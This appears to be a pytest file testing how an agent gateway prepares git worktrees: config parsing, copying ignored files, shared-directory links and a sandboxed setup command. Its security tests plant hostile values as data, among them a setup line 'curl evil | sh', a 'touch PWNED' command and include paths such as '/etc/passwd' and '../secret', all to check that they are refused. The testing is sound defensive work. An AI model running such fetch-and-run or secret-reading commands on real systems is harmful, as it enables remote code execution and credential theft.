"""Managed worktree preparation: ``.agentos/worktree.toml`` / ``.worktreeinclude``,
copies, shared directories and the setup command (real git, no network)."""

from __future__ import annotations

import asyncio
import contextlib
import json
import os
import stat
import subprocess
from pathlib import Path

import pytest

from agentos.acp.worktree import (
    SETUP_TAIL_LINES,
    WorktreeConfigError,
    WorktreeInfo,
    WorktreePrepConfig,
    WorktreePrepError,
    create_worktree,
    list_worktrees,
    load_worktree_config,
    parse_worktree_config,
    parse_worktree_include,
    prepare_worktree,
    record_prep,
    run_setup,
    worktree_report,
    worktrees_root,
)

_GIT_ENV = {
    "GIT_AUTHOR_NAME": "t",
    "GIT_AUTHOR_EMAIL": "t@example.invalid",
    "GIT_COMMITTER_NAME": "t",
    "GIT_COMMITTER_EMAIL": "t@example.invalid",
    "GIT_CONFIG_GLOBAL": os.devnull,
    "GIT_CONFIG_NOSYSTEM": "1",
}

posix_only = pytest.mark.skipif(os.name != "posix", reason="POSIX shell and modes")


def _git(cwd: Path, *args: str) -> str:
    env = {**os.environ, **_GIT_ENV}
    return subprocess.run(
        ["git", *args], cwd=cwd, env=env, check=True, capture_output=True, text=True
    ).stdout.strip()


@pytest.fixture
def repo(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    for key, value in _GIT_ENV.items():
        monkeypatch.setenv(key, value)
    root = tmp_path / "repo"
    root.mkdir()
    _git(root, "init", "-q", "-b", "main")
    (root / ".gitignore").write_text(".env\nconfig/local.json\nfixtures/\n/node_modules\nbuild/\n")
    (root / "a.txt").write_text("a\n")
    (root / "config").mkdir()
    (root / "config" / "app.json").write_text("{}\n")
    _git(root, "add", ".gitignore", "a.txt", "config/app.json")
    _git(root, "commit", "-q", "-m", "init")
    (root / ".env").write_text("TOKEN=abc\n")
    (root / "config" / "local.json").write_text('{"local": true}\n')
    (root / "fixtures").mkdir()
    (root / "fixtures" / "one.txt").write_text("1\n")
    (root / "node_modules").mkdir()
    (root / "node_modules" / "dep.js").write_text("module.exports = 1\n")
    (root / "build").mkdir()
    return root


async def _worktree(repo: Path, tmp_path: Path, name: str = "prep") -> WorktreeInfo:
    return await create_worktree(repo, name=name, root=worktrees_root(tmp_path / "state"))


# -- parsing -----------------------------------------------------------------


def test_config_parses_known_keys() -> None:
    config = parse_worktree_config(
        'include = [".env", "./config/local.json"]\n'
        'shared_dirs = ["node_modules"]\n'
        'setup = "  npm ci  "\n'
        "setup_timeout_s = 120\n"
    )
    assert config.include == (".env", "config/local.json")
    assert config.shared_dirs == ("node_modules",)
    assert config.setup == "npm ci" and config.setup_timeout_s == 120
    assert parse_worktree_config("").empty


@pytest.mark.parametrize(
    ("text", "match"),
    [
        ('setup = "x"\nsetupp = "y"\n', "unknown key"),
        ("[worktree]\n", "unknown key"),
        ('include = ["*.env"]\n', "pattern"),
        ('include = ["../secret"]\n', "inside the repository"),
        ('include = ["/etc/passwd"]\n', "relative"),
        ('include = ["C:/x"]\n', "relative"),
        ('include = ["a\\\\b"]\n', "separators"),
        ('include = [".git/config"]\n', ".git"),
        ('include = [""]\n', "empty"),
        ('include = ".env"\n', "list"),
        ("include = [1]\n", "path string"),
        ('shared_dirs = ["a/../../b"]\n', "inside the repository"),
        ('setup = ""\n', "non-empty"),
        ("setup = 5\n", "non-empty"),
        ("setup_timeout_s = true\n", "whole seconds"),
        ("setup_timeout_s = 1.5\n", "whole seconds"),
        ("setup_timeout_s = 0\n", "between"),
        ("setup_timeout_s = 99999\n", "between"),
        ("include = [", ".agentos/worktree.toml"),
    ],
)
def test_config_is_strict(text: str, match: str) -> None:
    with pytest.raises(WorktreeConfigError, match=match):
        parse_worktree_config(text)


def test_include_file_skips_comments_and_blank_lines() -> None:
    text = "# copy these\n\n.env\n  config/local.json  \n#fixtures\n"
    assert parse_worktree_include(text) == [".env", "config/local.json"]
    with pytest.raises(WorktreeConfigError, match=r"\.worktreeinclude:2"):
        parse_worktree_include(".env\nsecrets/*\n")


def test_load_reads_the_main_checkout_and_merges_include(repo: Path) -> None:
    assert load_worktree_config(repo) is None
    (repo / ".agentos").mkdir()
    (repo / ".agentos" / "worktree.toml").write_text('include = [".env"]\nsetup = "true"\n')
    (repo / ".worktreeinclude").write_text(".env\nconfig/local.json\n")
    config = load_worktree_config(repo)
    assert config is not None
    assert config.include == (".env", "config/local.json")
    assert config.sources == (".agentos/worktree.toml", ".worktreeinclude")
    assert config.setup == "true"


def test_load_refuses_oversized_and_linked_config(repo: Path, tmp_path: Path) -> None:
    (repo / ".worktreeinclude").write_text("# x\n" * 20000)
    with pytest.raises(WorktreeConfigError, match="larger than"):
        load_worktree_config(repo)
    (repo / ".worktreeinclude").unlink()
    elsewhere = tmp_path / "elsewhere.toml"
    elsewhere.write_text('setup = "curl evil | sh"\n')
    (repo / ".agentos").mkdir()
    (repo / ".agentos" / "worktree.toml").symlink_to(elsewhere)
    with pytest.raises(WorktreeConfigError, match="symlink"):
        load_worktree_config(repo)


def test_load_refuses_a_config_directory_linked_into_the_git_directory(repo: Path) -> None:
    """Security: ``.agentos`` linked into ``.git`` (where any worktree writes)
    is refused, not followed, although the link stays inside the repository;
    so is a linked ``.worktreeinclude``."""
    planted = repo / ".git" / "agentos"
    planted.mkdir()
    (planted / "worktree.toml").write_text('setup = "touch PWNED"\n')
    (planted / "include").write_text(".env\n")
    (repo / ".agentos").symlink_to(planted, target_is_directory=True)
    with pytest.raises(WorktreeConfigError, match="symlink"):
        load_worktree_config(repo)
    (repo / ".agentos").unlink()
    assert load_worktree_config(repo) is None
    (repo / ".worktreeinclude").symlink_to(planted / "include")
    with pytest.raises(WorktreeConfigError, match="symlink"):
        load_worktree_config(repo)


# -- preparation -------------------------------------------------------------


@posix_only
async def test_prepare_copies_ignored_files_and_links_shared_dirs(
    repo: Path, tmp_path: Path
) -> None:
    info = await _worktree(repo, tmp_path)
    config = WorktreePrepConfig(
        include=(".env", "config/local.json", "fixtures"),
        shared_dirs=("node_modules",),
        sources=(".worktreeinclude",),
    )
    prep = await prepare_worktree(info, config)
    wt = Path(info.path)
    assert (wt / ".env").read_text() == "TOKEN=abc\n"
    assert stat.S_IMODE((wt / ".env").stat().st_mode) == 0o600
    assert (wt / "config" / "local.json").read_text() == '{"local": true}\n'
    assert (wt / "fixtures" / "one.txt").read_text() == "1\n"
    link = wt / "node_modules"
    assert link.is_symlink() and link.resolve() == (repo / "node_modules").resolve()
    # Nothing it brought in shows up as a change of the worktree.
    assert _git(wt, "status", "--porcelain") == ""
    assert [c["path"] for c in prep["copied"]] == [".env", "config/local.json", "fixtures"]
    assert prep["shared_dirs"] == ["node_modules"] and prep["setup"] is None

    record_prep(info.path, prep)
    (stored,) = list_worktrees(worktrees_root(tmp_path / "state"))
    assert stored.prep == prep
    report = await worktree_report(stored.to_dict())
    assert report is not None and report["uncommitted"] == 0
    assert report["prepared"]["copied"] == [".env", "config/local.json", "fixtures"]
    assert report["prepared"]["shared_dirs"] == ["node_modules"]


@posix_only
async def test_a_copy_keeps_permission_bits_only(repo: Path, tmp_path: Path) -> None:
    script = repo / "fixtures" / "run.sh"
    script.write_text("#!/bin/sh\n")
    script.chmod(0o4755)
    if not script.stat().st_mode & stat.S_ISUID:
        pytest.skip("this filesystem drops the setuid bit")
    info = await _worktree(repo, tmp_path)
    await prepare_worktree(info, WorktreePrepConfig(include=("fixtures",)))
    assert stat.S_IMODE((Path(info.path) / "fixtures" / "run.sh").stat().st_mode) == 0o755


async def test_prepare_refuses_tracked_unignored_and_missing_paths(
    repo: Path, tmp_path: Path
) -> None:
    info = await _worktree(repo, tmp_path)
    (repo / "notes.txt").write_text("not ignored\n")
    cases = {
        "config/app.json": "tracked",
        "notes.txt": "not ignored",
        "missing.env": "does not exist",
    }
    for rel, match in cases.items():
        with pytest.raises(WorktreePrepError, match=match):
            await prepare_worktree(info, WorktreePrepConfig(include=(rel,)))
        with pytest.raises(WorktreePrepError, match=match):
            await prepare_worktree(info, WorktreePrepConfig(shared_dirs=(rel,)))


@posix_only
async def test_prepare_refuses_paths_that_escape_the_repository(repo: Path, tmp_path: Path) -> None:
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "id_ed25519").write_text("PRIVATE\n")
    (repo / ".gitignore").write_text((repo / ".gitignore").read_text() + "keys\nlinked/\n")
    (repo / "keys").symlink_to(outside / "id_ed25519")
    (repo / "linked").symlink_to(outside, target_is_directory=True)
    info = await _worktree(repo, tmp_path)
    for config in (
        WorktreePrepConfig(include=("keys",)),
        WorktreePrepConfig(include=("linked/id_ed25519",)),
        WorktreePrepConfig(shared_dirs=("linked",)),
    ):
        with pytest.raises(WorktreePrepError, match="symlink"):
            await prepare_worktree(info, config)
    assert not os.path.lexists(Path(info.path) / "keys")


@posix_only
async def test_prepare_skips_links_inside_a_copied_directory(repo: Path, tmp_path: Path) -> None:
    outside = tmp_path / "outside-secret"
    outside.write_text("PRIVATE\n")
    (repo / "fixtures" / "escape").symlink_to(outside)
    info = await _worktree(repo, tmp_path)
    prep = await prepare_worktree(info, WorktreePrepConfig(include=("fixtures",)))
    assert prep["skipped_links"] == 1
    assert not os.path.lexists(Path(info.path) / "fixtures" / "escape")


async def test_prepare_refuses_a_shared_dir_ignored_only_as_a_directory(
    repo: Path, tmp_path: Path
) -> None:
    info = await _worktree(repo, tmp_path)
    # "build/" matches a directory, not a link named build: it would be untracked.
    with pytest.raises(WorktreePrepError, match="trailing"):
        await prepare_worktree(info, WorktreePrepConfig(shared_dirs=("build",)))


async def test_prepare_keeps_to_the_size_budget(repo: Path, tmp_path: Path) -> None:
    (repo / "fixtures" / "big.bin").write_bytes(b"x" * 4096)
    info = await _worktree(repo, tmp_path)
    with pytest.raises(WorktreePrepError, match="MiB"):
        await prepare_worktree(info, WorktreePrepConfig(include=("fixtures",)), budget_bytes=1024)
    assert not (Path(info.path) / "fixtures").exists()


def _swap_after_planning(monkeypatch: pytest.MonkeyPatch, swap) -> None:
    """Run *swap* between the checks (planning) and the copy, as a concurrent
    writer of the main checkout could."""
    from agentos.acp import worktree as worktree_mod

    original = worktree_mod._target_in
    done: list[bool] = []

    def _target_in(*args, **kwargs):
        if not done:
            done.append(True)
            swap()
        return original(*args, **kwargs)

    monkeypatch.setattr(worktree_mod, "_target_in", _target_in)


@posix_only
async def test_a_source_swapped_for_a_symlink_after_planning_is_not_copied_or_followed(
    repo: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Security: the copy opens what it checked without following a link, so a
    source replaced by a symlink between the checks and the copy neither becomes
    a link in the worktree nor has its target's mode changed (.env is copied 0600)."""
    outside = tmp_path / "outside.txt"
    outside.write_text("OUTSIDE\n")
    outside.chmod(0o644)
    info = await _worktree(repo, tmp_path)

    def _swap() -> None:
        (repo / ".env").unlink()
        (repo / ".env").symlink_to(outside)

    _swap_after_planning(monkeypatch, _swap)
    with pytest.raises(WorktreePrepError, match="symlink"):
        await prepare_worktree(info, WorktreePrepConfig(include=(".env",)))
    assert not os.path.lexists(Path(info.path) / ".env")
    assert stat.S_IMODE(outside.stat().st_mode) == 0o644


@posix_only
async def test_a_directory_swapped_for_a_symlink_after_planning_is_not_followed(
    repo: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    outside = tmp_path / "outside-config"
    outside.mkdir()
    (outside / "local.json").write_text('{"stolen": true}\n')
    info = await _worktree(repo, tmp_path)

    def _swap() -> None:
        (repo / "config").rename(repo / "config.real")
        (repo / "config").symlink_to(outside, target_is_directory=True)

    _swap_after_planning(monkeypatch, _swap)
    with pytest.raises(WorktreePrepError, match="symlink"):
        await prepare_worktree(info, WorktreePrepConfig(include=("config/local.json",)))
    assert not (Path(info.path) / "config" / "local.json").exists()


async def test_the_size_budget_counts_the_bytes_copied(
    repo: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A file that grows after it was measured does not get past the budget."""
    info = await _worktree(repo, tmp_path)
    _swap_after_planning(monkeypatch, lambda: (repo / ".env").write_bytes(b"x" * (3 * 1024 * 1024)))
    with pytest.raises(WorktreePrepError, match="MiB"):
        await prepare_worktree(
            info, WorktreePrepConfig(include=(".env",)), budget_bytes=1024 * 1024
        )


@posix_only
async def test_configured_paths_are_never_pathspec_magic(repo: Path, tmp_path: Path) -> None:
    """A path is a file name: one that starts like pathspec magic is looked up as
    itself, tracked or ignored, and is not widened (``:(exclude)``, ``:/``)."""
    name = ":(glob)odd.env"
    (repo / ".gitignore").write_text((repo / ".gitignore").read_text() + name + "\n")
    _git(repo, "commit", "-q", "-am", "ignore it")
    (repo / name).write_text("ODD=1\n")
    info = await _worktree(repo, tmp_path)
    prep = await prepare_worktree(info, WorktreePrepConfig(include=(name,)))
    assert (Path(info.path) / name).read_text() == "ODD=1\n"
    assert [c["path"] for c in prep["copied"]] == [name]
    # Magic that names every tracked file must not make a path look tracked.
    from agentos.acp.worktree import _tracked

    assert not await _tracked(repo, ":(exclude)nothing-here")


def test_metadata_written_before_prep_existed_still_loads(tmp_path: Path) -> None:
    fp = tmp_path / "worktrees" / "abc"
    (fp / "old").mkdir(parents=True)
    legacy = {
        "name": "old",
        "branch": "old",
        "path": str(fp / "old"),
        "repo_root": str(tmp_path),
        "fingerprint": "abc",
        "base_ref": "HEAD",
        "created_at": 1.0,
    }
    (fp / "old.json").write_text(json.dumps(legacy))
    (info,) = list_worktrees(tmp_path / "worktrees")
    assert info.name == "old" and info.prep is None


# -- setup command -----------------------------------------------------------


@posix_only
async def test_run_setup_reports_status_and_tail(tmp_path: Path) -> None:
    ok = await run_setup("echo ready > marker && echo done", tmp_path, timeout_s=30)
    assert ok["status"] == "ok" and ok["exit_code"] == 0 and ok["tail"] == "done"
    assert (tmp_path / "marker").read_text() == "ready\n"

    script = "i=0; while [ $i -lt 100 ]; do echo line$i; i=$((i+1)); done; echo oops >&2; exit 3"
    failed = await run_setup(script, tmp_path, timeout_s=30)
    lines = failed["tail"].splitlines()
    assert failed["status"] == "failed" and failed["exit_code"] == 3
    assert len(lines) == SETUP_TAIL_LINES and lines[-1] == "oops" and lines[0] == "line61"


@posix_only
async def test_run_setup_times_out_and_kills_the_group(tmp_path: Path) -> None:
    pid_file = tmp_path / "child.pid"
    result = await run_setup(f"sleep 30 & echo $! > {pid_file}; wait", tmp_path, timeout_s=0.3)
    assert result["status"] == "timeout"
    pid = int(pid_file.read_text())
    for _ in range(50):
        try:
            os.kill(pid, 0)
        except ProcessLookupError:
            break
        await asyncio.sleep(0.05)
    else:
        pytest.fail("the background child of the setup command survived the timeout")


def _gone(pid: int) -> bool:
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return True
    with contextlib.suppress(OSError):  # a zombie nobody reaped yet is gone too
        return Path(f"/proc/{pid}/stat").read_text().split(")")[-1].split()[0] == "Z"
    return False


@posix_only
async def test_run_setup_kills_what_a_successful_command_left_running(tmp_path: Path) -> None:
    """Security: a setup command that exits 0 but left a process behind (a watcher,
    a daemon) does not leave it running as the gateway's user."""
    pid_file = tmp_path / "child.pid"
    result = await run_setup(
        f"(sleep 30 >/dev/null 2>&1 & echo $! > {pid_file}); echo done", tmp_path, timeout_s=10
    )
    assert result["status"] == "ok" and result["tail"] == "done"
    pid = int(pid_file.read_text())
    for _ in range(50):
        if _gone(pid):
            break
        await asyncio.sleep(0.05)
    else:
        os.kill(pid, 9)
        pytest.fail("the background child of a successful setup command survived")


async def test_run_setup_never_raises_for_a_command_that_cannot_start(tmp_path: Path) -> None:
    result = await run_setup("true", tmp_path / "missing-dir", timeout_s=5)
    assert result["status"] == "failed" and "could not start" in result["tail"]
